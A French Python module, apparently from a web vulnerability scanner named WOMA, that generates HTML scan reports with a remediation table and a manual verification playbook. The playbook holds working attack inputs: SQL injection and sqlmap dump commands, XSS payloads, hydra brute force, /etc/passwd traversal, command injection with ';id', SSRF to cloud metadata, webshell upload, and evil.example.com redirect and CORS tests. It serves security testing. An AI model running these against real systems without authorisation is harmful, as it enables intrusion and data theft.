# core/reporter.py - Version corrigée
"""
WOMA Reporter - Générateur de rapports
Version: Production 1.0 - Windows compatible
"""

import json
import os
import re
import html as html_lib
from datetime import datetime
from pathlib import Path
from typing import Dict, List, Optional

from utils.logger import LoggerMixin
from core.i18n import t, normalize_lang
from core.compliance_mapping import map_finding
from core.confidence_score import score_finding, confidence_label, confidence_description

class ReportGenerator(LoggerMixin):
    """Générateur de rapports"""
    
    def __init__(self, config: Dict):
        self.config = config
        
        # Récupérer le chemin depuis la config
        output_path = config.get('output', {}).get('path', 'output/reports')
        
        # Convertir en Path absolu
        if not Path(output_path).is_absolute():
            # Si chemin relatif, le résoudre par rapport au dossier racine
            base_dir = Path(config.get('paths', {}).get('base', '.'))
            self.reports_dir = (base_dir / output_path).resolve()
        else:
            self.reports_dir = Path(output_path).resolve()
        
        # Créer le dossier
        try:
            self.reports_dir.mkdir(parents=True, exist_ok=True)
            self.logger.info(f"✅ ReportGenerator initialisé - {self.reports_dir}")
        except Exception as e:
            self.logger.error(f"Erreur création dossier rapports: {e}")
            # Fallback vers un dossier temporaire
            import tempfile
            self.reports_dir = Path(tempfile.gettempdir()) / "woma_reports"
            self.reports_dir.mkdir(parents=True, exist_ok=True)
            self.logger.warning(f"⚠️ Utilisation du dossier temporaire: {self.reports_dir}")
    
    async def generate(self, results: Dict, lang: str = 'fr') -> str:
        """Génère un rapport à partir des résultats"""
        lang = normalize_lang(lang)
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        target = results.get('target', 'unknown').replace('http://', '').replace('https://', '').replace('/', '_')
        report_file = self.reports_dir / f"scan_{target}_{timestamp}.html"

        try:
            html = self._generate_html(results, lang=lang)
            
            with open(report_file, 'w', encoding='utf-8') as f:
                f.write(html)
            
            self.logger.info(f"✅ Rapport généré: {report_file}")
            return str(report_file)
        except Exception as e:
            self.logger.error(f"Erreur génération rapport: {e}")
            return f"Erreur: {e}"
    
    async def generate_from_file(self, file_path: str, format_type: str) -> str:
        """Génère un rapport à partir d'un fichier existant"""
        self.logger.info(f"📄 Conversion de {file_path} vers {format_type}")
        return f"Rapport converti en {format_type}"
    
    # ===== HELPERS DE FORMATAGE =====

    @staticmethod
    def _clean_text(text) -> str:
        """Nettoie un texte des caractères ASCII art (boîtes) et normalise"""
        if text is None:
            return ''
        text = str(text)
        # Retirer les caractères de dessin de boîtes
        text = re.sub(r'[║╠╣╔╗╚╝╬═╞╡┌┐└┘├┤┬┴┼─│]', '', text)
        return text.strip()

    @staticmethod
    def _normalize_severity(severity) -> str:
        """Normalise la sévérité (Severity.LOW -> low)"""
        s = str(severity).replace('Severity.', '').lower().strip()
        return s if s in ('critical', 'high', 'medium', 'low', 'info') else 'info'

    def _format_description(self, desc) -> str:
        """Formate la description : nettoie l'ASCII art, gère les listes multi-lignes"""
        if not desc:
            return ''
        lines = [self._clean_text(l) for l in str(desc).split('\n')]
        lines = [l for l in lines if len(l) > 1]
        if not lines:
            return ''
        if len(lines) <= 1:
            return f"<p>{html_lib.escape(lines[0])}</p>"
        # Multi-lignes : liste à puces
        items = ''.join(f"<li>{html_lib.escape(l)}</li>" for l in lines)
        return f"<ul class='desc-list'>{items}</ul>"

    def _format_solution(self, solution) -> str:
        """Formate la solution : chaque numérotation '1.' '2.' sur sa propre ligne"""
        if not solution:
            return "<span class='muted'>N/A</span>"
        text = self._clean_text(solution)
        # Aplatir les espaces internes mais garder les sauts logiques
        text = re.sub(r'[ \t]+', ' ', text)
        # Découper avant chaque numéro "1." "2)" etc. ou tiret de liste
        # On insère un séparateur avant les marqueurs de numérotation
        parts = re.split(r'(?:(?<=\s)|^)(?=\d+[\.\)]\s)', text)
        parts = [p.strip() for p in parts if p.strip()]
        if len(parts) <= 1:
            # Pas de numérotation : essayer les tirets
            dash_parts = [p.strip(' -') for p in re.split(r'\n|(?<=\s)-\s', text) if p.strip(' -')]
            if len(dash_parts) > 1:
                items = ''.join(f"<li>{html_lib.escape(p)}</li>" for p in dash_parts)
                return f"<ol class='sol-list'>{items}</ol>"
            return f"<span>{html_lib.escape(text)}</span>"
        # Liste numérotée : séparer l'intro (avant "1.") des items
        intro = ''
        items = ''
        for p in parts:
            if re.match(r'^\d+[\.\)]\s', p):
                clean = re.sub(r'^\d+[\.\)]\s*', '', p).strip()
                if clean:
                    items += f"<li>{html_lib.escape(clean)}</li>"
            else:
                intro = f"<span>{html_lib.escape(p)}</span>"
        return f"{intro}<ol class='sol-list'>{items}</ol>"

    # ===== TABLE DE CLASSIFICATION DES CORRECTIONS =====

    # Corrections de référence par catégorie de faille (mot-clé -> correction)
    _FIX_GUIDE = [
        ('http', 'HTTP non chiffré', "Activer HTTPS (TLS 1.2+), rediriger 301 tout le trafic HTTP vers HTTPS, activer HSTS."),
        ('bucket', 'Stockage cloud exposé (S3/GCS)', "Restreindre l'accès public (bucket policy / IAM), chiffrer les données, activer les logs d'accès et le versioning."),
        ('rate', 'Absence de rate limiting', "Limiter par IP/utilisateur/token, retourner 429 + Retry-After, monitorer et bloquer les abus."),
        ('blocage de compte', 'Pas de verrouillage de compte', "Verrouiller le compte après 5–10 échecs, ajouter CAPTCHA et délai progressif."),
        ('blocage ip', 'Pas de blocage IP', "Mettre en place une limitation et un blocage basés sur l'adresse IP."),
        ('header', 'En-têtes de sécurité manquants', "Ajouter HSTS, X-Frame-Options, X-Content-Type-Options, CSP, Referrer-Policy."),
        ('sous-domaine', 'Sous-domaine inactif', "Supprimer l'enregistrement DNS s'il n'est plus utilisé (évite le subdomain takeover)."),
        ('upload', 'Upload de fichiers', "Valider type MIME et extension, limiter la taille, stocker hors webroot, scanner antivirus."),
        ('sql', 'Injection SQL', "Utiliser des requêtes paramétrées, valider les entrées, principe du moindre privilège DB."),
        ('xss', 'Cross-Site Scripting (XSS)', "Échapper la sortie selon le contexte (HTML/JS), CSP stricte, valider les entrées."),
    ]

    def _classify(self, vuln) -> Optional[tuple]:
        """Retourne (label, correction) pour une vuln en fonction de mots-clés"""
        haystack = (str(vuln.get('name', '')) + ' ' + str(vuln.get('description', ''))).lower()
        for keyword, label, fix in self._FIX_GUIDE:
            if keyword in haystack:
                return (label, fix)
        return None

    def _generate_classification_table(self, vulns: List) -> str:
        """Génère un tableau récapitulatif : type de faille, nombre, sévérité max, correction"""
        # Regrouper par classification
        groups = {}  # label -> {count, sev, fix}
        sev_order = {'critical': 4, 'high': 3, 'medium': 2, 'low': 1, 'info': 0}
        for v in vulns:
            cls = self._classify(v)
            if not cls:
                label, fix = (self._clean_text(v.get('name', 'Autre')), self._clean_text(v.get('solution', '')) or 'Vérification manuelle recommandée.')
            else:
                label, fix = cls
            sev = self._normalize_severity(v.get('severity', 'info'))
            if label not in groups:
                groups[label] = {'count': 0, 'sev': sev, 'fix': fix}
            groups[label]['count'] += 1
            if sev_order.get(sev, 0) > sev_order.get(groups[label]['sev'], 0):
                groups[label]['sev'] = sev

        if not groups:
            return ''

        # Trier par sévérité décroissante
        ordered = sorted(groups.items(), key=lambda kv: sev_order.get(kv[1]['sev'], 0), reverse=True)
        rows = ''
        for label, data in ordered:
            sev = data['sev']
            rows += f"""
            <tr>
                <td><strong>{html_lib.escape(label)}</strong></td>
                <td><span class="{sev}">{sev.upper()}</span></td>
                <td style="text-align:center">{data['count']}</td>
                <td>{html_lib.escape(data['fix'])}</td>
            </tr>"""
        return f"""
    <h2>🛠️ Classification des failles &amp; corrections</h2>
    <table class="fix-table">
        <thead>
            <tr><th>Type de faille</th><th>Sévérité</th><th>Occurrences</th><th>Comment corriger</th></tr>
        </thead>
        <tbody>{rows}
        </tbody>
    </table>"""

    # ===== PLAYBOOK D'EXPLOITATION / VÉRIFICATION MANUELLE =====
    # Chaque entrée : comment reproduire ET confirmer la faille à la main.
    # Placeholders : {url} = URL exacte du finding, {base} = schéma+host, {host} = host seul.
    # Ordre = du plus spécifique au plus générique (première correspondance gagne).
    _EXPLOIT_GUIDE = [
        {
            'keys': ['sql injection', 'sqli', 'injection sql', 'error-based', 'union-based', 'blind sql'],
            'title': 'Injection SQL',
            'goal': "Prouver qu'on peut faire exécuter du SQL arbitraire et extraire des données de la base.",
            'steps': [
                ("Ajouter une apostrophe au paramètre suspect et observer si une erreur SQL apparaît :",
                 "curl -s \"{url}\" --data-urlencode \"id=1'\" | grep -iE 'sql|mysql|syntax|mariadb'"),
                ("Tester une condition toujours vraie vs toujours fausse (différence de réponse = injectable) :",
                 "curl -s \"{url}?id=1'+OR+'1'='1\" ; curl -s \"{url}?id=1'+AND+'1'='2\""),
                ("Extraire réellement les données avec le moteur intégré de WOMA (comme sqlmap) :",
                 "kra exploit-sqli \"{url}?id=1\" --dump"),
                ("Ou confirmer avec sqlmap :",
                 "sqlmap -u \"{url}?id=1\" --batch --dbs"),
            ],
            'confirm': "VRAIE faille si : une erreur SQL fuit, OU la réponse « 1=1 » diffère de « 1=2 », OU WOMA/sqlmap extrait des noms de bases/tables.",
            'fp': "FAUX POSITIF si : la réponse est identique avec et sans payload et aucune erreur n'apparaît (le paramètre est peut-être filtré ou non utilisé en SQL).",
        },
        {
            'keys': ['xss', 'cross-site scripting', 'cross site scripting', 'script injection'],
            'title': 'Cross-Site Scripting (XSS)',
            'goal': "Prouver qu'un script fourni par l'attaquant s'exécute dans le navigateur de la victime.",
            'steps': [
                ("Injecter un marqueur unique et vérifier s'il ressort NON échappé dans le HTML :",
                 "curl -s \"{url}?q=woma7317<b>x</b>\" | grep -o 'woma7317<b>x</b>'"),
                ("Si le marqueur ressort tel quel (avec les balises), tester un vrai payload dans le navigateur :",
                 "{url}?q=<script>alert(document.domain)</script>"),
                ("Payload sans <script> (contournement de filtres basiques) :",
                 "{url}?q=<img src=x onerror=alert(document.domain)>"),
            ],
            'confirm': "VRAIE faille si : l'alerte JavaScript s'affiche dans le navigateur, OU le grep retrouve les balises intactes (non transformées en &lt;b&gt;).",
            'fp': "FAUX POSITIF si : la sortie est encodée (&lt;b&gt; au lieu de <b>) — le contenu est neutralisé et ne s'exécute pas.",
        },
        {
            'keys': ['panel', 'admin panel', 'panneau admin', 'login page', 'page de connexion',
                     'wp-admin', 'administration', 'backend', 'interface admin', 'dashboard'],
            'title': "Panneau d'administration accessible",
            'goal': "Vérifier si l'interface d'admin est réellement atteignable et si on peut s'y connecter.",
            'steps': [
                ("Ouvrir l'URL dans le navigateur et confirmer que c'est bien un formulaire de connexion admin (pas une 404 stylée) :",
                 "curl -s -o /dev/null -w '%{http_code}\\n' \"{url}\""),
                ("Repérer les noms exacts des champs du formulaire (login/password) :",
                 "curl -s \"{url}\" | grep -iE 'name=\"(user|login|email|pass|pwd)'"),
                ("Tester les identifiants par défaut / faibles en POST (adapter les noms de champs à l'étape précédente) :",
                 "curl -s -c cook.txt \"{url}\" -d 'username=admin&password=admin' -L | grep -iE 'logout|déconnexion|dashboard|tableau de bord'"),
                ("Liste rapide à essayer manuellement dans le navigateur : admin/admin, admin/password, admin/admin123, "
                 "administrator/(vide), + le nom du site comme mot de passe.", None),
                ("Si un compte est trouvé, brute-force ciblé pour montrer l'absence de verrouillage :",
                 "hydra -l admin -P wordlist.txt \"{host}\" http-post-form \"{url}:username=^USER^&password=^PASS^:échec\""),
            ],
            'confirm': "VRAIE faille si : la page renvoie 200 avec un vrai formulaire ET qu'un couple identifiant/mot de passe donne accès au tableau de bord (présence de « Déconnexion », menu admin, etc.).",
            'fp': "FAUX POSITIF si : la page redirige vers l'accueil, renvoie 404/403, ou reste bloquée sur l'écran de login sans jamais accepter d'identifiants.",
        },
        {
            'keys': ['default credential', 'identifiants par défaut', 'default password', 'mot de passe par défaut',
                     'weak credential', 'identifiants faibles'],
            'title': 'Identifiants par défaut / faibles',
            'goal': "Se connecter réellement avec un couple identifiant/mot de passe connu.",
            'steps': [
                ("Essayer les couples classiques en navigateur ou en POST :",
                 "curl -s -c cook.txt \"{url}\" -d 'username=admin&password=admin' -L | grep -iE 'logout|dashboard'"),
                ("Couples à tester : admin/admin, admin/password, root/root, admin/(nom du site), test/test.", None),
            ],
            'confirm': "VRAIE faille si : un couple donne accès à une zone authentifiée.",
            'fp': "FAUX POSITIF si : aucun couple n'est accepté (message d'erreur d'authentification à chaque essai).",
        },
        {
            'keys': ['directory listing', 'autoindex', 'index of', 'listing de répertoire', 'directory browsing'],
            'title': 'Listing de répertoire activé',
            'goal': "Confirmer que le serveur liste le contenu d'un dossier au lieu de le protéger.",
            'steps': [
                ("Ouvrir l'URL — un vrai listing affiche « Index of / » et des liens vers les fichiers :",
                 "curl -s \"{url}\" | grep -iE 'Index of|Parent Directory|<title>Index'"),
                ("Cartographier tout ce qui est exposé avec WOMA :",
                 "kra repertory \"{base}\""),
            ],
            'confirm': "VRAIE faille si : la page renvoie la liste cliquable des fichiers du dossier (« Index of … »).",
            'fp': "FAUX POSITIF si : la page renvoie une vraie page HTML, un index.html, ou une 403/404.",
        },
        {
            'keys': ['.git', 'git expo', 'git leak', 'source code disclosure', 'code source expo', 'svn expo'],
            'title': 'Dépôt Git/SVN exposé',
            'goal': "Récupérer le code source complet depuis les métadonnées de versioning laissées en ligne.",
            'steps': [
                ("Confirmer que le dossier .git est servi :",
                 "curl -s -o /dev/null -w '%{http_code}\\n' \"{base}/.git/HEAD\""),
                ("Reconstituer l'arborescence et télécharger les sources avec WOMA (technique git-dumper) :",
                 "kra recon \"{base}\" --git"),
            ],
            'confirm': "VRAIE faille si : /.git/HEAD renvoie 200 avec « ref: refs/heads/… » → le code source est récupérable.",
            'fp': "FAUX POSITIF si : /.git/HEAD renvoie 404/403 (le dossier n'est pas réellement exposé).",
        },
        {
            'keys': ['.env', 'wp-config', 'config expo', 'backup', 'sauvegarde', '.sql', 'dump', 'sensitive file',
                     'fichier sensible', 'database dump'],
            'title': 'Fichier sensible / de configuration exposé',
            'goal': "Télécharger le fichier et prouver qu'il contient des secrets (mots de passe DB, clés API).",
            'steps': [
                ("Récupérer le fichier et regarder son contenu :",
                 "curl -s \"{url}\" | head -50"),
                ("Chercher des secrets dedans :",
                 "curl -s \"{url}\" | grep -iE 'password|secret|api[_-]?key|db_|token'"),
            ],
            'confirm': "VRAIE faille si : le fichier se télécharge (200) et contient des identifiants/clés en clair.",
            'fp': "FAUX POSITIF si : le fichier renvoie 404/403, ou que le serveur exécute le PHP au lieu de servir la source (réponse vide).",
        },
        {
            'keys': ['local file inclusion', 'lfi', 'path traversal', 'directory traversal', 'traversée de répertoire'],
            'title': 'Inclusion de fichier locale / Traversée de répertoire',
            'goal': "Lire un fichier système arbitraire du serveur via un paramètre.",
            'steps': [
                ("Tester la lecture de /etc/passwd :",
                 "curl -s \"{url}?file=../../../../../../etc/passwd\" | grep 'root:'"),
                ("Contournement via wrapper PHP (récupère le code source PHP en base64) :",
                 "curl -s \"{url}?file=php://filter/convert.base64-encode/resource=index.php\""),
            ],
            'confirm': "VRAIE faille si : la réponse contient « root:x:0:0 » (contenu de /etc/passwd) ou du base64 décodable en code source.",
            'fp': "FAUX POSITIF si : la réponse est identique à la normale, ou une erreur « file not found » sans divulgation.",
        },
        {
            'keys': ['command injection', 'os command', 'injection de commande', 'rce', 'remote code execution',
                     'exécution de code'],
            'title': 'Injection de commande système (RCE)',
            'goal': "Faire exécuter une commande système par le serveur.",
            'steps': [
                ("Injecter une commande via séparateur shell et chercher sa sortie :",
                 "curl -s \"{url}\" --data-urlencode 'host=127.0.0.1;id' | grep -E 'uid=[0-9]+'"),
                ("Variante temporisée (si pas de sortie visible) — la réponse doit mettre ~5s :",
                 "curl -s -o /dev/null -w '%{time_total}\\n' \"{url}\" --data-urlencode 'host=127.0.0.1;sleep 5'"),
            ],
            'confirm': "VRAIE faille si : la sortie « uid=…gid=… » apparaît, OU le payload « sleep 5 » ralentit la réponse de ~5s.",
            'fp': "FAUX POSITIF si : aucune sortie de commande et aucun délai (l'entrée est filtrée).",
        },
        {
            'keys': ['open redirect', 'redirection ouverte', 'unvalidated redirect'],
            'title': 'Redirection ouverte',
            'goal': "Prouver que le site redirige vers un domaine externe arbitraire (phishing).",
            'steps': [
                ("Demander une redirection vers un domaine externe et lire l'en-tête Location :",
                 "curl -s -I \"{url}?next=https://evil.example.com\" | grep -i '^location:'"),
            ],
            'confirm': "VRAIE faille si : l'en-tête « Location: » pointe vers evil.example.com (domaine non contrôlé par le site).",
            'fp': "FAUX POSITIF si : la redirection reste sur le domaine d'origine ou est ignorée.",
        },
        {
            'keys': ['cors', 'access-control-allow-origin', 'cross-origin'],
            'title': 'Configuration CORS permissive',
            'goal': "Prouver qu'un site tiers peut lire les réponses authentifiées.",
            'steps': [
                ("Envoyer une Origin arbitraire et voir si le serveur la reflète avec credentials :",
                 "curl -s -I -H 'Origin: https://evil.example.com' \"{url}\" | grep -i 'access-control-allow-'"),
            ],
            'confirm': "VRAIE faille si : la réponse renvoie « Access-Control-Allow-Origin: https://evil.example.com » ET « Allow-Credentials: true ».",
            'fp': "FAUX POSITIF si : l'en-tête est absent, vaut une origine fixe attendue, ou « * » sans credentials (impact faible).",
        },
        {
            'keys': ['clickjacking', 'x-frame-options', 'frame-ancestors'],
            'title': 'Clickjacking (absence de X-Frame-Options)',
            'goal': "Prouver que la page peut être chargée dans une iframe pirate.",
            'steps': [
                ("Vérifier l'absence de protection anti-framing :",
                 "curl -s -I \"{url}\" | grep -iE 'x-frame-options|content-security-policy'"),
                ("Créer une page test poc.html et l'ouvrir : si la cible s'affiche dans l'iframe, c'est exploitable.",
                 "<iframe src=\"{url}\" width=800 height=600></iframe>"),
            ],
            'confirm': "VRAIE faille si : aucun en-tête X-Frame-Options/CSP frame-ancestors ET la page s'affiche dans l'iframe.",
            'fp': "FAUX POSITIF si : « X-Frame-Options: DENY/SAMEORIGIN » ou « frame-ancestors » est présent (l'iframe reste vide).",
        },
        {
            'keys': ['security header', 'missing header', 'en-tête', 'en-tete', 'hsts', 'strict-transport',
                     'x-content-type', 'referrer-policy', 'content-security-policy', 'headers de sécurité'],
            'title': 'En-têtes de sécurité manquants',
            'goal': "Constater quels en-têtes protecteurs sont absents.",
            'steps': [
                ("Lister tous les en-têtes de réponse :",
                 "curl -s -I \"{url}\""),
                ("Vérifier précisément les manquants :",
                 "curl -s -I \"{url}\" | grep -iE 'strict-transport|content-security|x-frame|x-content-type|referrer-policy'"),
            ],
            'confirm': "VRAIE faille si : les lignes correspondantes sont absentes de la sortie.",
            'fp': "Impact réel faible seul ; à corréler avec d'autres failles. Pas un « faux positif » mais rarement critique isolément.",
        },
        {
            'keys': ['http non', 'cleartext', 'unencrypted', 'non chiffré', 'no https', 'sans https', 'http clair'],
            'title': 'Trafic HTTP non chiffré',
            'goal': "Prouver que le site répond en clair sur HTTP (interception possible).",
            'steps': [
                ("Vérifier que la version HTTP répond sans forcer la redirection HTTPS :",
                 "curl -s -I \"http://{host}/\" | head -5"),
            ],
            'confirm': "VRAIE faille si : http:// renvoie 200 avec du contenu (pas de redirection 301/302 vers https://).",
            'fp': "FAUX POSITIF si : http:// renvoie immédiatement « 301 Location: https://… » (redirection correcte).",
        },
        {
            'keys': ['cookie', 'httponly', 'secure flag', 'samesite', 'session cookie'],
            'title': 'Attributs de cookie de session faibles',
            'goal': "Confirmer que les cookies de session manquent de HttpOnly/Secure/SameSite.",
            'steps': [
                ("Lire les en-têtes Set-Cookie :",
                 "curl -s -I \"{url}\" | grep -i 'set-cookie'"),
            ],
            'confirm': "VRAIE faille si : le cookie de session n'a pas « HttpOnly » (vol via XSS) ou pas « Secure » (fuite en HTTP).",
            'fp': "FAUX POSITIF si : le Set-Cookie contient déjà HttpOnly; Secure; SameSite.",
        },
        {
            'keys': ['ssl', 'tls', 'certificate', 'certificat', 'cipher', 'chiffrement faible', 'weak cipher'],
            'title': 'Configuration SSL/TLS',
            'goal': "Vérifier la validité du certificat et la force des protocoles/ciphers.",
            'steps': [
                ("Inspecter le certificat et la chaîne :",
                 "openssl s_client -connect {host}:443 -servername {host} < /dev/null 2>/dev/null | openssl x509 -noout -dates -issuer"),
                ("Audit complet (protocoles obsolètes, ciphers faibles) :",
                 "testssl.sh {host}"),
            ],
            'confirm': "VRAIE faille si : certificat expiré/auto-signé, ou SSLv3/TLS1.0/ciphers RC4-3DES acceptés.",
            'fp': "FAUX POSITIF si : certificat valide et seuls TLS 1.2/1.3 avec ciphers forts sont acceptés.",
        },
        {
            'keys': ['subdomain takeover', 'takeover', 'dangling', 'sous-domaine inactif', 'sous domaine'],
            'title': 'Subdomain takeover',
            'goal': "Confirmer qu'un sous-domaine pointe vers un service tiers non réclamé.",
            'steps': [
                ("Vérifier la cible du CNAME :",
                 "kra domain-info {host}"),
                ("Charger le sous-domaine — une page d'erreur du fournisseur (« NoSuchBucket », « There isn't a GitHub Pages site here ») indique une prise de contrôle possible :",
                 "curl -s \"{url}\" | grep -iE 'NoSuchBucket|no such|not found|isn.t a GitHub'"),
            ],
            'confirm': "VRAIE faille si : le CNAME pointe vers un service tiers ET ce service renvoie une erreur « ressource inexistante » (réclamable).",
            'fp': "FAUX POSITIF si : le sous-domaine sert un vrai contenu (déjà réclamé) ou ne résout pas.",
        },
        {
            'keys': ['idor', 'insecure direct object', 'référence directe', 'broken access', 'contrôle d\'accès',
                     'authorization', 'privilege'],
            'title': "IDOR / Contrôle d'accès défaillant",
            'goal': "Accéder à la ressource d'un autre utilisateur en changeant un identifiant.",
            'steps': [
                ("Récupérer sa propre ressource puis incrémenter l'ID :",
                 "curl -s -b cook.txt \"{url}?id=1000\" ; curl -s -b cook.txt \"{url}?id=1001\""),
                ("Comparer : si on lit les données d'un autre compte sans y avoir droit, c'est un IDOR.", None),
            ],
            'confirm': "VRAIE faille si : changer l'ID renvoie les données d'un autre utilisateur (nom, email, commande…).",
            'fp': "FAUX POSITIF si : le serveur renvoie 403/404 ou une page vide pour les ID qui ne nous appartiennent pas.",
        },
        {
            'keys': ['ssrf', 'server-side request forgery', 'forge de requête'],
            'title': 'SSRF (Server-Side Request Forgery)',
            'goal': "Faire émettre au serveur une requête vers une cible interne choisie.",
            'steps': [
                ("Pointer le paramètre vers un service interne / métadonnées cloud :",
                 "curl -s \"{url}?url=http://169.254.169.254/latest/meta-data/\""),
            ],
            'confirm': "VRAIE faille si : la réponse renvoie du contenu interne (métadonnées cloud, page d'un service local).",
            'fp': "FAUX POSITIF si : la requête est bloquée/filtrée ou renvoie une erreur sans contenu interne.",
        },
        {
            'keys': ['csrf', 'cross-site request forgery', 'anti-csrf', 'jeton csrf'],
            'title': 'CSRF (absence de jeton anti-CSRF)',
            'goal': "Vérifier qu'une action sensible peut être déclenchée sans jeton unique.",
            'steps': [
                ("Inspecter le formulaire : chercher un champ token/nonce caché :",
                 "curl -s \"{url}\" | grep -iE 'csrf|token|nonce|_wpnonce'"),
            ],
            'confirm': "VRAIE faille si : le formulaire d'action sensible n'a AUCUN jeton unique par requête.",
            'fp': "FAUX POSITIF si : un champ csrf/token/nonce est présent, ou l'action est protégée par SameSite strict.",
        },
        {
            'keys': ['file upload', 'upload de fichier', 'téléversement', 'unrestricted upload'],
            'title': 'Upload de fichier non restreint',
            'goal': "Téléverser un fichier exécutable (webshell) et l'exécuter.",
            'steps': [
                ("Tenter d'envoyer un fichier .php et récupérer son URL de stockage :",
                 "curl -s -F 'file=@shell.php' \"{url}\""),
                ("Appeler le fichier uploadé — s'il s'exécute, RCE :",
                 "curl -s \"{base}/uploads/shell.php?c=id\""),
            ],
            'confirm': "VRAIE faille si : le .php est accepté ET exécuté (renvoie « uid=… »).",
            'fp': "FAUX POSITIF si : l'extension est rejetée, ou le fichier est stocké mais servi en texte (non exécuté).",
        },
        {
            'keys': ['open port', 'port ouvert', 'service expo', 'ftp', 'ssh', 'smtp', 'redis', 'mysql', 'database exposed'],
            'title': 'Port / service exposé',
            'goal': "Confirmer le service, sa version et sa configuration (auth, chiffrement).",
            'steps': [
                ("Audit du service avec le moteur intégré de WOMA :",
                 "kra exploit-port {host} <port>"),
                ("Détail des versions et scripts par défaut :",
                 "nmap -sV -sC -p <port> {host}"),
            ],
            'confirm': "VRAIE faille si : le service accepte une connexion anonyme, expose sa version, ou n'impose pas le chiffrement.",
            'fp': "FAUX POSITIF si : le port est filtré/fermé, ou l'accès exige une authentification forte et du TLS imposé.",
        },
        {
            'keys': ['robots', 'sitemap', 'search engine discovery', 'découverte'],
            'title': 'Découverte via robots.txt / sitemap',
            'goal': "Voir quels chemins « cachés » sont révélés aux moteurs.",
            'steps': [
                ("Lire robots.txt et sitemap :",
                 "curl -s \"{base}/robots.txt\" ; curl -s \"{base}/sitemap.xml\""),
                ("Cartographier tout le site à partir de ces indices :",
                 "kra repertory \"{base}\""),
            ],
            'confirm': "À exploiter : chaque « Disallow: » pointe souvent vers une zone sensible à tester manuellement.",
            'fp': "Purement informatif : ce n'est pas une faille en soi, mais une source de pistes.",
        },
        {
            'keys': ['information disclosure', 'server:', 'server version', 'x-powered-by', 'version disclosure',
                     'divulgation', 'banner'],
            'title': "Divulgation d'information (version serveur)",
            'goal': "Confirmer la fuite de version et l'utiliser pour chercher des CVE connues.",
            'steps': [
                ("Lire les en-têtes qui révèlent la stack :",
                 "curl -s -I \"{url}\" | grep -iE 'server:|x-powered-by:|x-aspnet'"),
                ("Chercher des vulnérabilités connues pour cette version (ex. nginx/1.28.0) :",
                 "searchsploit nginx 1.28"),
            ],
            'confirm': "Info exploitable : une version précise permet de cibler des CVE ; à recouper avec les CVE publiques.",
            'fp': "Impact faible isolément — utile surtout comme pré-requis d'une autre attaque.",
        },
        {
            'keys': ['email', 'adresse email', 'e-mail'],
            'title': "Exposition d'adresses email",
            'goal': "Confirmer que des emails sont récoltables dans la source (spam/phishing ciblé).",
            'steps': [
                ("Extraire les adresses de la page :",
                 "curl -s \"{url}\" | grep -oE '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}'"),
            ],
            'confirm': "VRAI si : de vraies adresses (nominatives ou internes) apparaissent — récoltables par un bot.",
            'fp': "FAUX POSITIF fréquent : « exemple@domaine », adresse de contact publique volontaire, ou faux motif capté dans du JS. Vérifier que ce sont de vraies boîtes.",
        },
        {
            'keys': ['base64'],
            'title': 'Chaîne Base64 dans la source',
            'goal': "Décoder la chaîne pour voir si elle cache un secret.",
            'steps': [
                ("Récupérer la chaîne base64 puis la décoder :",
                 "curl -s \"{url}\" | grep -oE '[A-Za-z0-9+/]{40,}={0,2}' | head -1 | base64 -d"),
            ],
            'confirm': "VRAIE faille si : le décodage révèle un identifiant, un token, une clé ou une donnée sensible.",
            'fp': "TRÈS SOUVENT un faux positif : images inline (data:image), police web, hash CSS, ou blob JS légitime. Décoder pour trancher.",
        },
        {
            'keys': ['javascript comment', 'commentaire javascript', 'comment found', 'html comment', 'commentaire html'],
            'title': 'Commentaire dans le code source',
            'goal': "Lire les commentaires pour y chercher chemins internes, identifiants ou TODO sensibles.",
            'steps': [
                ("Extraire les commentaires HTML et JS de la page :",
                 "curl -s \"{url}\" | grep -oE '<!--.*?-->|//.*$|/\\*.*?\\*/'"),
            ],
            'confirm': "VRAI si : un commentaire révèle un chemin admin, un identifiant, une clé ou une info d'architecture.",
            'fp': "TRÈS SOUVENT un faux positif : commentaires de bibliothèques (jQuery, WordPress), licences, marqueurs de build. À lire, mais rarement exploitable.",
        },
    ]

    def _poc_for(self, vuln) -> Optional[dict]:
        """Trouve l'entrée du playbook correspondant à la vuln (première correspondance)."""
        haystack = (str(vuln.get('name', '')) + ' ' + str(vuln.get('type', '')) + ' '
                    + str(vuln.get('description', ''))).lower()
        for entry in self._EXPLOIT_GUIDE:
            if any(k in haystack for k in entry['keys']):
                return entry
        return None

    @staticmethod
    def _url_parts(url: str) -> dict:
        """Extrait {url}, {base}, {host} à partir de l'URL du finding."""
        from urllib.parse import urlparse
        u = str(url or '').strip()
        try:
            p = urlparse(u if '://' in u else 'https://' + u)
            host = p.netloc or p.path
            base = f"{p.scheme or 'https'}://{host}" if host else u
        except Exception:
            host, base = u, u
        return {'url': u or base, 'base': base, 'host': host}

    def _format_poc(self, vuln) -> str:
        """Génère le bloc « Vérification manuelle / PoC » d'une vuln."""
        entry = self._poc_for(vuln)
        parts = self._url_parts(vuln.get('url', ''))

        def sub(text):
            if text is None:
                return None
            return (str(text).replace('{url}', parts['url'])
                    .replace('{base}', parts['base'])
                    .replace('{host}', parts['host']))

        if not entry:
            # Playbook générique : au minimum, comment reproduire la requête
            steps = [
                ("Rejouer la requête et observer la réponse brute :",
                 f"curl -s -i \"{parts['url']}\""),
                ("Comparer avec une requête de référence pour isoler le comportement anormal.", None),
            ]
            title = "Vérification manuelle"
            goal = "Reproduire le finding à la main pour confirmer qu'il est réel."
            confirm = "VRAI si le comportement signalé se reproduit de façon fiable."
            fp = "FAUX POSITIF si la réponse est normale et que rien d'anormal n'est observable."
        else:
            steps = entry['steps']
            title = entry['title']
            goal = entry['goal']
            confirm = entry['confirm']
            fp = entry['fp']

        steps_html = ''
        for item in steps:
            instr, cmd = item if isinstance(item, (list, tuple)) else (item, None)
            instr = html_lib.escape(sub(instr) or '')
            cmd_s = sub(cmd)
            cmd_html = f"<pre class='poc-cmd'>{html_lib.escape(cmd_s)}</pre>" if cmd_s else ''
            steps_html += f"<li>{instr}{cmd_html}</li>"

        return f"""
                <details class="poc">
                    <summary>🔬 Vérifier / exploiter manuellement — {html_lib.escape(title)}</summary>
                    <p class="poc-goal"><strong>Objectif :</strong> {html_lib.escape(goal)}</p>
                    <ol class="poc-steps">{steps_html}</ol>
                    <p class="poc-confirm"><strong>✅ Vrai positif :</strong> {html_lib.escape(confirm)}</p>
                    <p class="poc-fp"><strong>⚠️ Faux positif :</strong> {html_lib.escape(fp)}</p>
                </details>"""

    @staticmethod
